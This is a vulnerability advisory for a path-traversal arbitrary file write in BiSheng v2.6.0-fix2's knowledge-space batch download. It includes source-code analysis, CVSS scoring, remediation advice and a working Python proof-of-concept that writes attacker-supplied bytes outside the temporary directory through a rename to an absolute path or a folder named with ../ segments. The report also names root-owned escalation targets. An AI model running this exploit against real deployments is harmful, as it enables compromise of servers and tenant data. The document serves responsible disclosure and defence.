# BiSheng v2.6.0-fix2 knowledge batch-download filename traversal allows arbitrary write (CWE-22, CVSS 8.8)

## Summary

BiSheng v2.6.0-fix2 turns the stored name of a knowledge-space file or folder into an on-disk path when it builds a batch-download archive: the name is joined onto a temporary directory with no basename, traversal, or realpath check, so an absolute name or a name containing ../ escapes that directory. Any authenticated user, including a self-registered ordinary user with no administrative role, can create a knowledge space (which requires the deployment's workbench embedding model to be configured), upload a file, rename it to an absolute path or attach it under a folder named with ../ sequences, and call the batch-download endpoint; the backend then writes the uploaded bytes to the attacker-chosen location and creates arbitrary directories. Because the backend container runs as root, the primitive reaches SSH authorization files, Python package startup hooks, application code, and configuration under paths the process can write; no LLM interaction or model output is involved in the write itself.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified on v2.6.0-fix2, the latest 2.6.x GitHub Release, commit 09b9b4d8, released 2026-08-11; earlier 2.x versions were not dynamically tested)
Component: knowledge-space file and folder management plus batch download (knowledge/api/endpoints/knowledge_space.py, knowledge/domain/services/knowledge_space_service.py); the knowledge-base batch download shares the same sink (knowledge/domain/services/knowledge_service.py)
CWE: CWE-22 (primary), CWE-73

ROOT CAUSE

The client-supplied upload filename is stored verbatim and survives every later step. The bare upload route itself requires no authentication, but it only stages bytes in the object store; the write is triggered by the authenticated space operations described below. The upload handler passes file.filename to the save helper, which extracts only the extension for its own UUID name and writes the original string into Redis without filtering:

    src/backend/bisheng/knowledge/api/endpoints/knowledge.py:75-81
      @router.post("/upload")
      async def upload_file(*, file: UploadFile = File(...)):
          try:
              file_name = file.filename
              validate_knowledge_upload_file_size(file_name, file.size)
              uuid_file_name = await KnowledgeService.save_upload_file_original_name(file_name)

    src/backend/bisheng/knowledge/domain/services/knowledge_service.py:887-898
      async def save_upload_file_original_name(cls, original_file_name: str) -> str:
          if not original_file_name:
              raise ServerError.http_exception("original_file_name is empty")
          file_ext = original_file_name.split(".")[-1]
          uuid_file_name = generate_uuid()
          redis_client = await get_redis_client()
          await redis_client.aset(f"file_name:{uuid_file_name}", original_file_name, expiration=86400)
          return f"{uuid_file_name}.{file_ext}"

When the file is attached to a knowledge space, the original name is read back and written to the KnowledgeFile row as file_name, with no validation beyond the column length limit (KNOWLEDGE_FILE_NAME_MAX_LENGTH = 500, src/backend/bisheng/knowledge/domain/models/knowledge_file.py:16,81):

    src/backend/bisheng/knowledge/domain/services/knowledge_service.py:1354, 1361, 1397-1400
      filepath, file_name = file_download(file_info.file_path)
      ...
      original_file_name = cls.get_upload_file_original_name(file_name)
      ...
      db_file = KnowledgeFile(
          knowledge_id=knowledge.id,
          tenant_id=knowledge.tenant_id,
          file_name=original_file_name,

The space rename handler is the shortest way to inject the name. It enforces only that the existing extension and the new extension are equal:

    src/backend/bisheng/knowledge/domain/services/knowledge_space_service.py:3672-3695
      async def rename_file(self, file_id: int, new_name: str) -> KnowledgeFile:
          ...
          if file_record.file_source == FileSource.WEB_LINK.value:
              new_name = self._normalize_web_link_display_name(new_name)
          else:
              old_suffix = file_record.file_name.rsplit(".", 1)[-1] if "." in file_record.file_name else ""
              new_suffix = new_name.rsplit(".", 1)[-1] if "." in new_name else ""
              if old_suffix != new_suffix:
                  raise SpaceFileExtensionError()

          if await SpaceFileDao.count_file_by_name(file_record.knowledge_id, new_name, exclude_id=file_id) > 0:
              raise SpaceFileNameDuplicateError()

          file_record.file_name = new_name

Folder names are stored the same way and later become a relative path segment:

    src/backend/bisheng/knowledge/domain/services/knowledge_space_service.py:2908-2918
          if await SpaceFileDao.count_folder_by_name(knowledge_id, folder_name, file_level_path) > 0:
              raise SpaceFolderDuplicateError()
          added_folder = await KnowledgeFileDao.aadd_file(
              KnowledgeFile(
                  knowledge_id=knowledge_id,
                  user_id=self.login_user.user_id,
                  user_name=self.login_user.user_name,
                  updater_id=self.login_user.user_id,
                  updater_name=self.login_user.user_name,
                  file_name=folder_name,

The batch-download service then builds the destination from those stored strings and writes the object bytes there:

    src/backend/bisheng/knowledge/domain/services/knowledge_space_service.py:4476-4500
                  rel_dir = resolve_dir_path(rec.file_level_path)
                  local_dir = os.path.join(tmp_dir, rel_dir) if rel_dir else tmp_dir
                  os.makedirs(local_dir, exist_ok=True)
                  local_path = os.path.join(local_dir, rec.file_name)
                  ...
                      response = minio.download_object_sync(object_name=target_object_name)
                      with open(local_path, "wb") as f:
                          for one in response.stream(65536):
                              f.write(one)

resolve_dir_path (knowledge_space_service.py:4451-4463) turns the stored file_level_path into "/".join(folder names); because folder names are unvalidated, a folder named with ../ makes local_dir relative to the temporary directory and walks out of it, and os.makedirs creates the escaped directory.

The knowledge-base variant has the identical sink, with the file name joined directly onto the temporary directory:

    src/backend/bisheng/knowledge/domain/services/knowledge_service.py:2305-2318
          with tempfile.TemporaryDirectory() as tmp_dir:
              zip_path = os.path.join(tmp_dir, zip_name)
              with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
                  for file in db_files:
                      object_name = file.object_name
                      if not object_name:
                          continue
                      local_path = os.path.join(tmp_dir, file.file_name)
                      try:
                          resp = minio_client.download_object_sync(object_name=object_name)
                          with open(local_path, "wb") as fh:
                              for chunk in resp.stream(65536):
                                  fh.write(chunk)
                          zf.write(local_path, arcname=file.file_name)

In this variant the archive entry name also comes from the stored name. Python's zipfile normalizes the stored name (it applies os.path.normpath and strips leading path separators, so an absolute name is archived with the leading slash removed, while a name containing ../ segments keeps them), so the produced ZIP carries ../ entry names to whoever extracts it (Zip Slip), in addition to the server-side write. This zip-entry issue belongs to the knowledge-base variant; the demonstrated space download composes archive names with os.path.relpath(..., tmp_dir) (knowledge_space_service.py:4519, 4526), so its entries are clean.

The backend process runs as root. Neither the application Dockerfile nor its base image drops privileges (src/backend/Dockerfile and src/backend/base.Dockerfile contain no USER directive):

    src/backend/Dockerfile:1-29 (excerpt; no USER directive exists in the file)
      FROM dataelement/bisheng-backend:base.v10
      WORKDIR /app
      ...
      CMD ["sh", "entrypoint.sh"]

Verification of the process identity during the dynamic run showed the file was created inside the backend container as uid=0, while the worker container contained no marker.

Authentication is required for the vulnerable operations:

    src/backend/bisheng/knowledge/api/dependencies.py:108-111
      async def get_knowledge_space_service(
              request: Request,
              session: AsyncSession = Depends(get_db_session),
              login_user: UserPayload = Depends(UserPayload.get_login_user),

The shipped compose publishes the backend on 7860 (docker/docker-compose.yml:83-86) and the frontend on 3001 (docker/docker-compose.yml:161-162). Self-registration is enabled — the registration route has no enable/disable gate (src/backend/bisheng/user/api/user.py:52-55) — and an ordinary (non-administrator) account is sufficient: normal users can create spaces (the create route requires a login and a quota check, src/backend/bisheng/knowledge/api/endpoints/knowledge_space.py:51-57; the workbench embedding-model prerequisite is at knowledge_space_service.py:1444-1446), the tested user had role_id=2, while the administrator role is 1 (src/backend/bisheng/database/constants.py:6), and GET /api/v1/user/admin returned "Quit that! You don't have rights to view this." for that session.

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "Filenames come from the browser, so a user cannot choose them." The multipart Content-Disposition filename is fully client-controlled. The pinned multipart parser (starlette 0.49.3, formparsers.py:204-214) performs no filename sanitization, and the application stores the string verbatim. Files can be uploaded with any name by a plain HTTP client.
- "The temporary directory confines the write." os.path.join discards the base directory when the second argument is absolute, so os.path.join(tmp_dir, "/tmp/x.txt") is "/tmp/x.txt". With a relative name containing ../, the kernel resolves the traversal when open() runs. In the folder route the escape is built before the join, and os.makedirs(local_dir, exist_ok=True) creates the escaped directory.
- "The rename endpoint validates the new name." It validates only that the extension is unchanged. A rename to /tmp/name.txt preserves .txt and succeeds; changing the extension is rejected with business code 18022. Repository-wide, secure_filename appears nowhere, and the knowledge package has no realpath or commonpath containment check.
- "Only administrators can create spaces or rename files." Any ordinary user can create a knowledge space (the create route requires a login and the workbench embedding-model configuration noted in the Summary and PoC preconditions, otherwise business code 10810, but no administrative role) and then rename files and folders inside it; the dynamic run used self-registered, non-admin accounts in three independent sessions.
- "Writing into the container filesystem is not a security boundary crossing." The backend runs as root with no USER directive, so the write primitive reaches /root/.ssh/authorized_keys, site-packages *.pth and sitecustomize.py, application .py files under /app, and supervisor or cron configuration. That is full code execution and control of every tenant's data, not a local scratch-file issue. The write target's parent directory must exist, which the folder route satisfies by creating it.
- "This is only a Zip Slip affecting the person who downloads the archive." The server-side write is the primary defect and was demonstrated independently of any archive consumer; the archive entry name is an additional downstream problem.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng v2.6.0-fix2 backend on port 7860.
  - An ordinary self-registered account (the script uses its session token).
  - The workbench embedding model configured (the knowledge-space upload path requires it).
  - Python 3.8+; standard library only.

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    export BISHENG_COOKIE='<bare access_token_cookie value, without the access_token_cookie= prefix>'
    (The script adds the access_token_cookie= prefix itself.)

Save the following as poc_bisheng_space_batch_download_traversal.py:



```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 knowledge batch-download filename traversal allows arbitrary write (CWE-22, CVSS 8.8)
# Dynamically verified 2026-11-21 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
COOKIE = os.environ.get("BISHENG_COOKIE", "").strip()
TAG = secrets.token_hex(4)
MARKER = "BISHENG_MARKER_" + TAG
DIR_MARKER = "BISHENG_MARKER_dir_" + TAG
PAYLOAD = ("%s benign marker written by the proof of concept\n" % MARKER).encode("utf-8")
PAYLOAD2 = ("%s benign marker written through the folder route\n" % DIR_MARKER).encode("utf-8")
BOUNDARY = "----bisheng" + secrets.token_hex(8)

def request(method, path, body=None, raw=None, headers=None):
    data = raw if raw is not None else (None if body is None else json.dumps(body).encode())
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    if COOKIE:
        req.add_header("Cookie", "access_token_cookie=" + COOKIE)
    for key, value in (headers or {}).items():
        req.add_header(key, value)
    try:
        with urllib.request.urlopen(req, timeout=120) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode()

def envelope(raw):
    try:
        parsed = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return None, None
    return parsed.get("status_code"), parsed.get("data")

def show(label, status, raw, limit=260):
    code, data = envelope(raw)
    text = raw.decode("utf-8", "replace")
    print("[*] %s: HTTP %s status_code %s" % (label, status, code))
    print("    " + text[:limit].replace("\n", " "))

def upload(knowledge_id, filename, content):
    body = b""
    body += ("--" + BOUNDARY + "\r\n").encode()
    body += ('Content-Disposition: form-data; name="file"; filename="%s"\r\n' % filename).encode()
    body += b"Content-Type: text/plain\r\n\r\n"
    body += content + b"\r\n"
    body += ("--" + BOUNDARY + "--\r\n").encode()
    return request("POST", "/api/v1/knowledge/upload/%d" % knowledge_id, raw=body,
                   headers={"Content-Type": "multipart/form-data; boundary=" + BOUNDARY})

if not COOKIE:
    print("[!] BISHENG_COOKIE is not set; the vulnerable operations require a login.")
    sys.exit(2)

# Case 0: confirm the session is an ordinary, non-admin user
status, raw = request("GET", "/api/v1/user/info")
show("0a user info", status, raw)
status, raw = request("GET", "/api/v1/user/admin")
show("0b admin-only endpoint (expected refusal)", status, raw)

# Case A: rename the file to an absolute path, then batch download
status, raw = request("POST", "/api/v1/knowledge/space",
                      {"name": "poc_space_" + TAG, "description": "marker poc"})
show("A1 create space", status, raw)
code, data = envelope(raw)
if status != 200 or not data:
    print("[!] Could not create a knowledge space (check the workbench embedding model, code 10810).")
    sys.exit(3)
space_id = data["id"]

status, raw = upload(space_id, "payload.txt", PAYLOAD)
show("A2 upload", status, raw)
code, data = envelope(raw)
file_path = data["file_path"]

status, raw = request("POST", "/api/v1/knowledge/space/%d/files" % space_id,
                      {"file_path": [file_path]})
show("A3 attach file", status, raw)
code, data = envelope(raw)
file_id = data[0]["id"]

absolute_name = "/tmp/" + MARKER + ".txt"
status, raw = request("PUT", "/api/v1/knowledge/space/%d/files/%d" % (space_id, file_id),
                      {"name": absolute_name})
show("A4 rename to " + absolute_name, status, raw)

status, raw = request("POST", "/api/v1/knowledge/space/%d/files/batch-download" % space_id,
                      {"file_ids": [file_id]})
show("A5 batch download", status, raw)
code, data = envelope(raw)
print("    archive url: " + str((data or {}).get("url"))[:120])

# Case B: folder name traversal, then batch download of the folder
traversal_folder = "../../../../tmp/" + DIR_MARKER
status, raw = request("POST", "/api/v1/knowledge/space/%d/folders" % space_id,
                      {"name": traversal_folder})
show("B1 create folder " + traversal_folder, status, raw)
code, data = envelope(raw)
folder_id = data["id"]

status, raw = upload(space_id, "payload2.txt", PAYLOAD2)
show("B2 upload second file", status, raw)
code, data = envelope(raw)
file_path2 = data["file_path"]

status, raw = request("POST", "/api/v1/knowledge/space/%d/files" % space_id,
                      {"file_path": [file_path2], "parent_id": folder_id})
show("B3 attach file under traversal folder", status, raw)

status, raw = request("POST", "/api/v1/knowledge/space/%d/files/batch-download" % space_id,
                      {"folder_ids": [folder_id]})
show("B4 batch download folder", status, raw)
code, data = envelope(raw)
print("    archive url: " + str((data or {}).get("url"))[:120])

# Verification and cleanup are printed, not executed.
print("")
print("[*] Verify inside the backend container:")
print("    docker exec <backend-container> ls -l %s" % absolute_name)
print("    docker exec <backend-container> cat %s" % absolute_name)
print("    docker exec <backend-container> ls -l /tmp/%s/payload2.txt" % DIR_MARKER)
print("    (the written bytes equal the uploaded payload bytes)")
print("[*] Cleanup:")
print("    DELETE %s/api/v1/knowledge/space/%d  (with the same session)" % (BASE, space_id))
print("    docker exec <backend-container> rm -f %s" % absolute_name)
print("    docker exec <backend-container> rm -rf /tmp/%s" % DIR_MARKER)
```

Expected result (v2.6.0-fix2, 2026-11-21, ordinary user_id=12 of role 2):
  - 0a returns HTTP 200 with the caller's user id and role [2]; 0b returns a refusal ("Quit that! You don't have rights to view this.") in the body.
  - A1 returns HTTP 200 and creates space id 19; A2 returns a MinIO presigned file_path; A3 returns the new file id (13 in the recorded run).
  - A4 returns HTTP 200: the rename to an absolute .txt path is accepted because the extension is unchanged.
  - A5 returns HTTP 200 with a presigned ZIP URL. The backend writes the uploaded bytes to /tmp/BISHENG_MARKER_<tag>.txt as uid=0; in the recorded run the file content matched byte for byte (sha256 2abc69de...). The escape also means the file is outside the temporary directory and therefore is not added to the archive.
  - B1 returns HTTP 200 and creates a folder whose stored name is ../../../../tmp/BISHENG_MARKER_dir_<tag>; B3 attaches the second file under it; B4 returns HTTP 200 and the backend creates /tmp/BISHENG_MARKER_dir_<tag>/ and writes payload2.txt there (sha256 33687a35... in the recorded run).
  - Negative control: renaming to a normal name and downloading writes nothing at the absolute path; the target file appears only after the batch-download call. A rename that changes the extension is rejected with business code
    18022. An unauthenticated batch-download request returns HTTP 401.
  - An independent rerun with a different ordinary user (user_id=13, role 2) reproduced both routes: 51 bytes written with sha256 34c394cd... for the rename route and a byte-identical payload2.txt under the created directory with sha256 046e6f48... for the folder route.

## Impact

Vulnerability class: improper limitation of a pathname to a restricted directory (CWE-22, path traversal) with external control of a file name or path (CWE-73), leading to arbitrary file write and arbitrary directory creation.

Who is affected: deployments that expose the knowledge-space features and allow normal users to create spaces, which is the default configuration (self-registration has no enable/disable gate, src/backend/bisheng/user/api/user.py:52-55; the space-create route requires only a login and a quota check, src/backend/bisheng/knowledge/api/endpoints/knowledge_space.py:51-57). The operations require a login but not an administrative role: the tested accounts were self-registered ordinary users with role 2 (src/backend/bisheng/database/constants.py:4) while the administrator role is 1 (src/backend/bisheng/database/constants.py:6). Creating a space requires the workbench embedding model to be configured (src/backend/bisheng/knowledge/domain/services/knowledge_space_service.py:1444-1446), an environment prerequisite present on a configured deployment.

Attacker capabilities:
  - Write attacker-controlled bytes to any path the backend process can write, given that the target's parent directory exists (the folder route creates missing directories).
  - Choose the target through a file rename (absolute path) or through a folder name containing ../ segments, both stored without sanitization.
  - Because the backend runs as root with no privilege drop, reach /root/.ssh/authorized_keys, site-packages *.pth and sitecustomize.py, application code under /app, and supervisor or cron configuration, which yields code execution and access to every tenant's data and database credentials.
  - Create arbitrary directories, and, in the knowledge-base batch-download variant, produce archives whose entry names contain ../ segments (Zip Slip for whoever extracts them; the tested space variant composes archive names with os.path.relpath under the temporary directory, so its entries are clean).
  - The write content is exactly the bytes the attacker uploaded; no parsing or LLM involvement is needed.

CVSS 3.1: 8.8 (High) - CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H
  AV:N  the knowledge-space API is reachable over the network (shipped compose publishes the backend on 7860 at docker/docker-compose.yml:83-86)
  AC:L  the operations are ordinary API calls; no special conditions, races, or target-specific secrets are needed
  PR:L  a normal authenticated account is required; self-registration is enabled (src/backend/bisheng/user/api/user.py:52-55) and no administrative role is needed
  UI:N  no other user interaction is required
  S:U   the file API and the container filesystem it writes to are in the same deployment security scope
  C:H   the write primitive reaches root-only paths and, through code execution, all tenant data and credentials
  I:H   arbitrary files and directories can be created or overwritten with attacker-chosen content
  A:H   overwriting application code, configuration, or startup hooks can stop the service

Alternative scoring:
  - If the container filesystem is treated as a separate security scope from the web application, S:C gives CVSS 3.1 9.9 (Critical) (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H; impact 6.05 + exploitability 3.11, times the 1.08 Scope:Changed multiplier, is 9.89, which rounds up to 9.9).
  - If confidentiality is discounted because the primitive writes rather than reads, C:L gives CVSS 3.1 8.3 (High) (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:H); if availability is discounted instead, A:L gives the same 8.3 (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:L).
  - If a target file id or space id is treated as a secret that must be discovered first, AC:H gives CVSS 3.1 7.5 (High) (CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:H); the attacker creates the space and the ids, so AC:L is the primary.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified within the tested 2.6.x scope; v3.0.x was not tested for this issue. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `High` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| **Score** | `8.8` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.56)(1-0.56) = 0.914816; Impact (S:U) = 6.42 x 0.914816 = 5.873119; Exploitability = 8.22 x 0.85 x 0.77 x 0.62 x 0.85 = 2.835255; Base = roundup(5.873119 + 2.835255) = 8.8.

## Remediation

1. Reject any file or folder name that is absolute, contains a path separator, or contains a "." or ".." path segment, at upload, rename, and folder creation time.
2. Never use a user-supplied name as a filesystem path. Generate the on-disk temporary name (for example a UUID) and keep the display name for the archive entry only.
3. After building the destination path, resolve it with os.path.realpath and require os.path.commonpath([tmp_dir, resolved]) == tmp_dir; otherwise refuse the download.
4. Sanitize archive entry names so they contain no absolute paths and no traversal segments.
5. Run the backend as a non-root user with a minimal writable filesystem, so a write primitive cannot reach package, SSH, or supervisor paths.
6. Add regression tests that rename a file to an absolute path and create a folder named with ../, and assert that batch download either rejects the request or keeps all output under its temporary directory.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-22 | Improper Limitation of a Pathname to a Restricted Directory | Primary weakness: the root cause described in Details. |
| 2 | CWE-73 | External Control of File Name or Path | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-21 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-24 | Reported privately to the vendor (GitHub Security Advisory GHSA-w9r2-8r66-75mm) |
| 2026-12-09 | This advisory published (vendor's 10-business-day response window expired 2026-12-08 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2945](https://github.com/dataelement/bisheng/issues/2945)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
